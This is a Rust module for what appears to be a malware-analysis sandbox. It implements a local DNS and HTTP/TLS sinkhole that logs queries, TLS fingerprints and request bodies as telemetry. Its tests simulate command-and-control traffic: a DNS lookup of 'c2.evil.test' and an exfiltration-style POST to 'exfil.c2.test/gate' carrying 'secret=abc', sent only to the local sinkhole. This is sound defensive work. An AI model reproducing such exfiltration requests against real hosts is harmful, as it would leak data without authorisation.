pub mod pcap;

use kinedex_protocol::{EventKind, TelemetryEvent, TelemetrySource};
use pcap::PcapWriter;
pub use pcap::{
    HttpRequestInfo, TlsClientHelloInfo, md5_hex, parse_http_request, parse_tls_client_hello,
};
use serde::{Deserialize, Serialize};
use std::net::{Ipv4Addr, Ipv6Addr, SocketAddr};
use std::path::PathBuf;
use std::sync::Arc;
use thiserror::Error;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, UdpSocket};
use tokio::sync::{mpsc, watch};

#[derive(Debug, Error)]
pub enum NetworkError {
    #[error("network sinkhole bind error: {0}")]
    Io(#[from] std::io::Error),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "kebab-case")]
pub enum NetworkMode {
    Disabled,
    #[default]
    HostOnlySinkhole,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SinkholeConfig {
    pub mode: NetworkMode,
    pub dns_bind_addr: SocketAddr,
    pub http_bind_addr: SocketAddr,
    pub sinkhole_ip: Ipv4Addr,
    #[serde(default)]
    pub pcap_path: Option<PathBuf>,
}

impl Default for SinkholeConfig {
    fn default() -> Self {
        Self {
            mode: NetworkMode::HostOnlySinkhole,
            dns_bind_addr: SocketAddr::from(([127, 0, 0, 1], 0)),
            http_bind_addr: SocketAddr::from(([127, 0, 0, 1], 0)),
            sinkhole_ip: Ipv4Addr::new(127, 0, 0, 1),
            pcap_path: None,
        }
    }
}

/// Active Host-side DNS & HTTP sinkhole handle. Dropping or calling `shutdown` stops listeners cleanly.
pub struct SinkholeHandle {
    pub dns_addr: Option<SocketAddr>,
    pub http_addr: Option<SocketAddr>,
    pub pcap_path: Option<PathBuf>,
    shutdown_tx: watch::Sender<bool>,
}

impl SinkholeHandle {
    pub fn shutdown(&self) {
        let _ = self.shutdown_tx.send(true);
    }
}

impl Drop for SinkholeHandle {
    fn drop(&mut self) {
        self.shutdown();
    }
}

/// Start isolated Host-side DNS/HTTP sinkhole listeners that emit `TelemetryEvent`s without external internet access.
pub async fn start_sinkhole(
    config: SinkholeConfig,
    event_tx: mpsc::Sender<TelemetryEvent>,
) -> Result<SinkholeHandle, NetworkError> {
    let (shutdown_tx, shutdown_rx) = watch::channel(false);

    if config.mode == NetworkMode::Disabled {
        return Ok(SinkholeHandle {
            dns_addr: None,
            http_addr: None,
            pcap_path: None,
            shutdown_tx,
        });
    }

    let pcap_writer = match &config.pcap_path {
        Some(path) => Some(Arc::new(PcapWriter::create(path)?)),
        None => None,
    };

    let dns_socket = UdpSocket::bind(config.dns_bind_addr).await?;
    let dns_addr = dns_socket.local_addr()?;

    let http_listener = TcpListener::bind(config.http_bind_addr).await?;
    let http_addr = http_listener.local_addr()?;

    // DNS sinkhole loop
    let dns_tx = event_tx.clone();
    let mut dns_shutdown = shutdown_rx.clone();
    let sink_ip = config.sinkhole_ip;
    let dns_pcap = pcap_writer.clone();
    tokio::spawn(async move {
        let mut buf = [0u8; 512];
        loop {
            tokio::select! {
                _ = dns_shutdown.changed() => break,
                recv = dns_socket.recv_from(&mut buf) => {
                    let Ok((len, peer)) = recv else { break; };
                    let packet = &buf[..len];
                    if let Some(writer) = &dns_pcap {
                        writer.write_udp_packet(peer, dns_addr, packet);
                    }
                    if let Some(q) = parse_dns_question(packet) {
                        let ev = TelemetryEvent::new_now(
                            EventKind::DnsQuery,
                            q.qname.clone(),
                            TelemetrySource::HostNetworkSink,
                        );
                        let _ = dns_tx.send(ev).await;
                        if let Some(tag_label) = match q.qtype {
                            16 => Some("TXT"),
                            65 => Some("HTTPS"),
                            _ => None,
                        } {
                            let meta_ev = TelemetryEvent::new_now(
                                EventKind::NetworkConnection,
                                format!("dns-qtype:{tag_label}:{}", q.qname),
                                TelemetrySource::HostNetworkSink,
                            );
                            let _ = dns_tx.send(meta_ev).await;
                        }
                    }
                    if let Some(reply) = build_dns_response(packet, sink_ip) {
                        if let Some(writer) = &dns_pcap {
                            writer.write_udp_packet(dns_addr, peer, &reply);
                        }
                        let _ = dns_socket.send_to(&reply, peer).await;
                    }
                }
            }
        }
    });

    // HTTP/TCP/TLS sinkhole loop
    let http_tx = event_tx;
    let mut http_shutdown = shutdown_rx;
    let tcp_pcap = pcap_writer;
    tokio::spawn(async move {
        loop {
            tokio::select! {
                _ = http_shutdown.changed() => break,
                accepted = http_listener.accept() => {
                    let Ok((mut stream, peer)) = accepted else { break; };
                    let tx = http_tx.clone();
                    let writer = tcp_pcap.clone();
                    tokio::spawn(async move {
                        let mut buf = [0u8; 4096];
                        let n = stream.read(&mut buf).await.unwrap_or(0);
                        let slice = &buf[..n];
                        if let Some(w) = &writer && n > 0 {
                            w.write_tcp_packet(peer, http_addr, slice);
                        }
                        if let Some(tls) = parse_tls_client_hello(slice) {
                            if let Some(sni) = &tls.sni {
                                let dns_ev = TelemetryEvent::new_now(
                                    EventKind::DnsQuery,
                                    sni.clone(),
                                    TelemetrySource::HostNetworkSink,
                                );
                                let _ = tx.send(dns_ev).await;
                            }
                            let conn_ev = TelemetryEvent::new_now(
                                EventKind::NetworkConnection,
                                format!(
                                    "tls-sni:{} [ver=0x{:04x} ciphers={} ja3_hash={} ja3={}] ({peer})",
                                    tls.sni.as_deref().unwrap_or("unknown"),
                                    tls.tls_version,
                                    tls.cipher_count,
                                    tls.ja3_hash,
                                    tls.ja3_string
                                ),
                                TelemetrySource::HostNetworkSink,
                            );
                            let _ = tx.send(conn_ev).await;
                        } else if let Some(http) = parse_http_request(slice) {
                            if let Some(host) = &http.host {
                                let host_only = host.split(':').next().unwrap_or(host).trim();
                                if !host_only.is_empty()
                                    && host_only.parse::<std::net::IpAddr>().is_err()
                                {
                                    let dns_ev = TelemetryEvent::new_now(
                                        EventKind::DnsQuery,
                                        host_only.to_string(),
                                        TelemetrySource::HostNetworkSink,
                                    );
                                    let _ = tx.send(dns_ev).await;
                                }
                            }
                            let ua = http.user_agent.as_deref().unwrap_or("-");
                            let host = http.host.as_deref().unwrap_or("-");
                            let body_part = http
                                .body_preview
                                .as_deref()
                                .map_or_else(String::new, |b| format!("; body={b}"));
                            let ev = TelemetryEvent::new_now(
                                EventKind::NetworkConnection,
                                format!(
                                    "http {} {}{} [ua={ua}{body_part}] ({peer})",
                                    http.method, host, http.path
                                ),
                                TelemetrySource::HostNetworkSink,
                            );
                            let _ = tx.send(ev).await;
                        } else {
                            let req_line = String::from_utf8_lossy(slice)
                                .lines()
                                .next()
                                .unwrap_or("tcp-connect")
                                .to_string();
                            let detail = format!("{peer} ({req_line})");
                            let ev = TelemetryEvent::new_now(
                                EventKind::NetworkConnection,
                                detail,
                                TelemetrySource::HostNetworkSink,
                            );
                            let _ = tx.send(ev).await;
                        }
                        let _ = stream
                            .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok")
                            .await;
                    });
                }
            }
        }
    });

    Ok(SinkholeHandle {
        dns_addr: Some(dns_addr),
        http_addr: Some(http_addr),
        pcap_path: config.pcap_path,
        shutdown_tx,
    })
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct DnsQuestion {
    pub qname: String,
    pub qtype: u16,
}

/// Extract the first DNS question QNAME and QTYPE from a raw UDP DNS packet safely.
pub fn parse_dns_question(packet: &[u8]) -> Option<DnsQuestion> {
    if packet.len() < 13 {
        return None;
    }
    let mut idx = 12usize;
    let mut labels = Vec::new();
    while idx < packet.len() {
        let len = packet[idx] as usize;
        if len == 0 {
            idx += 1;
            break;
        }
        // Reject compressed pointers in question section or out-of-bounds lengths.
        if (len & 0xc0) != 0 || idx + 1 + len > packet.len() {
            return None;
        }
        let label = std::str::from_utf8(&packet[idx + 1..idx + 1 + len]).ok()?;
        labels.push(label);
        idx += 1 + len;
    }
    if labels.is_empty() {
        return None;
    }
    let qtype = if idx + 2 <= packet.len() {
        u16::from_be_bytes([packet[idx], packet[idx + 1]])
    } else {
        1
    };
    Some(DnsQuestion {
        qname: labels.join("."),
        qtype,
    })
}

/// Extract the first DNS question QNAME from a raw UDP DNS packet safely.
pub fn parse_dns_qname(packet: &[u8]) -> Option<String> {
    parse_dns_question(packet).map(|q| q.qname)
}

/// Build a synthetic DNS response (Type `A` -> IPv4 sinkhole, Type `AAAA` -> IPv6 sinkhole, others -> NoError NODATA).
pub fn build_dns_response(query: &[u8], sinkhole_ip: Ipv4Addr) -> Option<Vec<u8>> {
    if query.len() < 13 {
        return None;
    }
    // Locate end of QNAME
    let mut idx = 12usize;
    while idx < query.len() {
        let len = query[idx] as usize;
        if len == 0 {
            idx += 1;
            break;
        }
        if (len & 0xc0) != 0 || idx + 1 + len > query.len() {
            return None;
        }
        idx += 1 + len;
    }
    // Need QTYPE (2) + QCLASS (2)
    if idx + 4 > query.len() {
        return None;
    }
    let qtype = u16::from_be_bytes([query[idx], query[idx + 1]]);
    let question_end = idx + 4;

    let mut resp = Vec::with_capacity(question_end + 28);
    resp.extend_from_slice(&query[..2]); // Transaction ID
    resp.extend_from_slice(&[0x81, 0x80]); // Standard query response, no error
    resp.extend_from_slice(&[0x00, 0x01]); // QDCOUNT = 1

    match qtype {
        1 => {
            resp.extend_from_slice(&[0x00, 0x01]); // ANCOUNT = 1
            resp.extend_from_slice(&[0x00, 0x00, 0x00, 0x00]); // NSCOUNT / ARCOUNT
            resp.extend_from_slice(&query[12..question_end]);
            resp.extend_from_slice(&[
                0xc0, 0x0c, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00, 0x00, 0x3c, 0x00, 0x04,
            ]);
            resp.extend_from_slice(&sinkhole_ip.octets());
        }
        28 => {
            let v6 = if sinkhole_ip.is_loopback() {
                Ipv6Addr::LOCALHOST
            } else {
                sinkhole_ip.to_ipv6_mapped()
            };
            resp.extend_from_slice(&[0x00, 0x01]); // ANCOUNT = 1
            resp.extend_from_slice(&[0x00, 0x00, 0x00, 0x00]);
            resp.extend_from_slice(&query[12..question_end]);
            resp.extend_from_slice(&[
                0xc0, 0x0c, 0x00, 0x1c, 0x00, 0x01, 0x00, 0x00, 0x00, 0x3c, 0x00, 0x10,
            ]);
            resp.extend_from_slice(&v6.octets());
        }
        _ => {
            // Valid empty NOERROR answer avoids resolver stalls on TXT/HTTPS/SRV lookups.
            resp.extend_from_slice(&[0x00, 0x00]); // ANCOUNT = 0
            resp.extend_from_slice(&[0x00, 0x00, 0x00, 0x00]);
            resp.extend_from_slice(&query[12..question_end]);
        }
    }
    Some(resp)
}

/// Build a minimal Type A DNS reply pointing to `sinkhole_ip`.
pub fn build_dns_a_response(query: &[u8], sinkhole_ip: Ipv4Addr) -> Option<Vec<u8>> {
    build_dns_response(query, sinkhole_ip)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[tokio::test]
    async fn dns_sinkhole_captures_query_and_replies() {
        let (tx, mut rx) = mpsc::channel(16);
        let handle = start_sinkhole(SinkholeConfig::default(), tx).await.unwrap();
        let dns_addr = handle.dns_addr.unwrap();

        // Build DNS query for "c2.evil.test"
        let mut query = vec![
            0x12, 0x34, 0x01, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        ];
        query.extend_from_slice(b"\x02c2\x04evil\x04test\x00");
        query.extend_from_slice(&[0x00, 0x01, 0x00, 0x01]);

        let client = UdpSocket::bind("127.0.0.1:0").await.unwrap();
        client.send_to(&query, dns_addr).await.unwrap();

        let mut resp = [0u8; 256];
        let (n, _) = client.recv_from(&mut resp).await.unwrap();
        assert!(n > query.len());
        assert_eq!(&resp[n - 4..n], &[127, 0, 0, 1]);

        let ev = rx.recv().await.unwrap();
        assert_eq!(ev.kind, EventKind::DnsQuery);
        assert_eq!(ev.detail, "c2.evil.test");
    }

    #[tokio::test]
    async fn dns_aaaa_and_http_post_body_captured_by_sinkhole() {
        let (tx, mut rx) = mpsc::channel(16);
        let handle = start_sinkhole(SinkholeConfig::default(), tx).await.unwrap();
        let dns_addr = handle.dns_addr.unwrap();
        let http_addr = handle.http_addr.unwrap();

        // AAAA query (QTYPE = 28)
        let mut aaaa = vec![
            0xaa, 0xbb, 0x01, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        ];
        aaaa.extend_from_slice(b"\x04ipv6\x04evil\x04test\x00");
        aaaa.extend_from_slice(&[0x00, 0x1c, 0x00, 0x01]);

        let udp = UdpSocket::bind("127.0.0.1:0").await.unwrap();
        udp.send_to(&aaaa, dns_addr).await.unwrap();
        let mut resp = [0u8; 256];
        let (n, _) = udp.recv_from(&mut resp).await.unwrap();
        assert!(n >= aaaa.len() + 28);
        assert_eq!(&resp[n - 16..n], &Ipv6Addr::LOCALHOST.octets());

        // HTTP POST with exfil body
        let mut tcp = tokio::net::TcpStream::connect(http_addr).await.unwrap();
        tcp.write_all(b"POST /gate HTTP/1.1\r\nHost: exfil.c2.test\r\nUser-Agent: Dropper/2\r\n\r\nsecret=abc")
            .await
            .unwrap();
        drop(tcp);

        let mut saw_dns = false;
        let mut saw_post_body = false;
        for _ in 0..8 {
            if let Ok(Some(ev)) =
                tokio::time::timeout(std::time::Duration::from_millis(200), rx.recv()).await
            {
                if ev.kind == EventKind::DnsQuery && ev.detail == "ipv6.evil.test" {
                    saw_dns = true;
                }
                if ev.kind == EventKind::NetworkConnection && ev.detail.contains("body=secret=abc")
                {
                    saw_post_body = true;
                }
                if saw_dns && saw_post_body {
                    break;
                }
            }
        }
        assert!(saw_dns);
        assert!(saw_post_body);
    }
}
